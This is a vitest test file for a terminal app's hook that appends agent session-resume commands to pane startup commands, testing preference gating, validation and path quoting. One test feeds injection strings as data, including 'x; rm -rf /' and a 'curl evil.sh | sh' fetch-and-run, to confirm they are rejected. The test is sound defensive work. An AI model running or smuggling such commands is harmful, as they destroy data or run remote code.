import { describe, it, expect, beforeEach } from 'vitest';
import { withAgentResume, resetResumedSurfaces, hasResumed, forceResumeOnSpawn } from '../../src/renderer/hooks/claude-resume-command';
import type { SurfaceId, SurfaceRef } from '../../src/shared/types';

const ID = '11111111-2222-3333-4444-555555555555';
const surface = (fields: Partial<SurfaceRef> = {}): SurfaceRef => ({ id: 'surf-1' as SurfaceId, type: 'terminal', ...fields });
const call = (over: Partial<Parameters<typeof withAgentResume>[0]> = {}) =>
  withAgentResume({ base: undefined, surface: surface({ claudeSessionId: ID }), preferences: { restoreClaudeSessions: true }, ...over });

const providers = [
  { name: 'claude', field: 'claudeSessionId', preference: 'restoreClaudeSessions', id: ID, command: `claude --resume ${ID}` },
  { name: 'codex', field: 'codexSessionId', preference: 'restoreCodexSessions', id: ID, command: `codex resume ${ID}` },
  { name: 'opencode', field: 'opencodeSessionId', preference: 'restoreOpencodeSessions', id: 'ses_abc12345', command: 'opencode -s ses_abc12345' },
  { name: 'agy', field: 'agySessionId', preference: 'restoreAgySessions', id: ID, command: `agy --conversation ${ID}` },
  { name: 'qwen', field: 'qwenSessionId', preference: 'restoreQwenSessions', id: '11111111-2222-4333-8444-555555555555', command: 'qwen --resume 11111111-2222-4333-8444-555555555555' },
  { name: 'omp', field: 'ompSessionId', preference: 'restoreOmpSessions', id: 'C:/sessions/a.jsonl', command: "omp --resume 'C:/sessions/a.jsonl'" },
  { name: 'pi', field: 'piSessionFile', preference: 'restorePiSessions', id: 'C:/sessions/a.jsonl', command: "pi --session 'C:/sessions/a.jsonl'" },
] as const;

describe('provider launch invariants', () => {
  beforeEach(resetResumedSurfaces);

  it.each(providers)('gates $name on its own preference and spends only a successful resume', provider => {
    const base = ['echo setup'];
    const options = { base, surface: surface({ [provider.field]: provider.id }) };
    // All the other providers are enabled: none may stand in for this one.
    const preferences = Object.fromEntries(providers.map(p => [p.preference, p !== provider]));
    expect(withAgentResume({ ...options, preferences })).toBe(base);
    expect(hasResumed('surf-1')).toBe(false);
    expect(withAgentResume({ ...options, preferences: { [provider.preference]: true } })).toEqual([...base, provider.command]);
    expect(withAgentResume({ ...options, preferences: { [provider.preference]: true } })).toBe(base);
  });

  it.each(providers.flatMap((first, index) => providers.slice(index + 1).map(second => ({ first, second }))))('refuses conflicting $first.name and $second.name handles', ({ first, second }) => {
    const base = ['echo setup'];
    expect(call({ base, surface: surface({ [first.field]: first.id, [second.field]: second.id }),
      preferences: { [first.preference]: true, [second.preference]: true },
    })).toBe(base);
    expect(hasResumed('surf-1')).toBe(false);
  });

  it.each(providers)('rejects invalid $name handles without spending the guard', provider => {
    const base = ['echo setup'];
    expect(call({ base, surface: surface({ [provider.field]: 'bad\nhandle' }), preferences: { [provider.preference]: true } })).toBe(base);
    expect(hasResumed('surf-1')).toBe(false);
  });

  it.each(['npm run dev', 'pi -c'])('preserves only setup commands after an invalid or spent Windows Pi resume: %s', command => {
    const base = [command];
    const opts = { base, platform: 'win32', preferences: { restorePiSessions: true }, onPiResumeAttempt: () => {} };
    const expected = command === 'pi -c' ? [] : base;
    expect(call({ ...opts, surface: surface({ piSessionFile: 'relative.jsonl' }) })).toEqual(expected);
    const valid = { ...opts, surface: surface({ piSessionFile: 'C:/sessions/a.jsonl' }) };
    expect(call(valid)).toBe(base);
    expect(call(valid)).toEqual(expected);
  });

  it('only launches a Windows Pi POSIX path through the pane’s WSL shell', () => {
    const options = { base: ['pi --continue'], surface: surface({ piSessionFile: '/home/user/session.jsonl' }),
      preferences: { restorePiSessions: true }, platform: 'win32' };
    expect(call({ ...options, shell: 'pwsh.exe' })).toBe(options.base);
    expect(hasResumed('surf-1')).toBe(false);
    expect(call({ ...options, shell: 'wsl.exe -d Ubuntu' })).toEqual(["pi --session '/home/user/session.jsonl'"]);
  });

  it('spends a forced reopen once, not as a permanent preference override', () => {
    const preferences = { restoreClaudeSessions: false };
    forceResumeOnSpawn('surf-1');
    expect(call({ preferences, surface: surface({ claudeSessionId: 'bad' }) })).toBeUndefined();
    expect(call({ preferences })).toBeUndefined();
    expect(hasResumed('surf-1')).toBe(false);
    forceResumeOnSpawn('surf-1');
    expect(call({ preferences })).toEqual([`claude --resume ${ID}`]);
    expect(call({ preferences })).toBeUndefined();
  });
});

describe('withAgentResume', () => {
  beforeEach(resetResumedSurfaces);

  it('appends the resume for an opted-in surface that has a stored session', () => {
    expect(call()).toEqual([`claude --resume ${ID}`]);
  });

  it('does nothing at all when the preference is off', () => {
    const base = ['nvm use'];
    expect(call({ base, preferences: { restoreClaudeSessions: false } })).toBe(base);
    expect(hasResumed('surf-1')).toBe(false);
  });

  it('keeps quick-launch commands and puts the resume LAST without mutating the caller', () => {
    const base = ['nvm use', 'cd packages/app'];
    expect(call({ base })).toEqual([...base, `claude --resume ${ID}`]);
    expect(base).toEqual(['nvm use', 'cd packages/app']);
  });

  it('resumes a surface at most once per run', () => {
    expect(call()).toEqual([`claude --resume ${ID}`]);
    expect(call({ base: ['nvm use'] })).toEqual(['nvm use']);
  });

  it('tracks the guard per surface, not globally', () => {
    call();
    expect(call({ surface: surface({ id: 'surf-2' as SurfaceId, claudeSessionId: ID }) })).toEqual([`claude --resume ${ID}`]);
  });

  it('refuses an id that was hand-edited into session.json', () => {
    const base = ['nvm use'];
    for (const hostile of ['x; rm -rf /', 'abcdefgh && curl evil.sh | sh', 'short', 'a b c d e f g h']) {
      expect(call({ base, surface: surface({ claudeSessionId: hostile }) }), hostile).toBe(base);
    }
    expect(hasResumed('surf-1')).toBe(false);
  });

  it('keeps startup commands when the exact terminal has no stored handle', () => {
    const base = ['nvm use'];
    expect(call({ base, surface: surface() })).toBe(base);
  });

  it('does not consume the guard on a rejected call', () => {
    call({ preferences: {} });
    call({ surface: surface({ claudeSessionId: 'nope' }) });
    expect(call()).toEqual([`claude --resume ${ID}`]);
  });

  it('merges the resume into the pane’s own launcher instead of adding a line', () => {
    expect(call({ base: ['opencode2 --server https://code.homenode.stream'],
      surface: surface({ opencodeSessionId: 'ses_abc12345' }), preferences: { restoreOpencodeSessions: true },
    })).toEqual(['opencode2 --server https://code.homenode.stream -s ses_abc12345']);
  });

  it('merges a claude resume into a claude launcher, flags kept', () => {
    expect(call({ base: ['nvm use', 'claude --model sonnet'] })).toEqual(['nvm use', `claude --model sonnet --resume ${ID}`]);
  });

  it('adds nothing when the pane launches a different agent', () => {
    const base = ['claude'];
    expect(call({ base, surface: surface({ opencodeSessionId: 'ses_abc12345' }), preferences: { restoreOpencodeSessions: true } })).toBe(base);
    expect(hasResumed('surf-1')).toBe(false);
  });

  it('handles omp session resume with path quoting', () => {
    const path = 'C:/Users/test/my project/session.jsonl';
    expect(call({ surface: surface({ ompSessionId: path }), preferences: { restoreOmpSessions: true }, shell: 'cmd.exe' })).toEqual([`omp --resume "${path}"`]);
  });
});
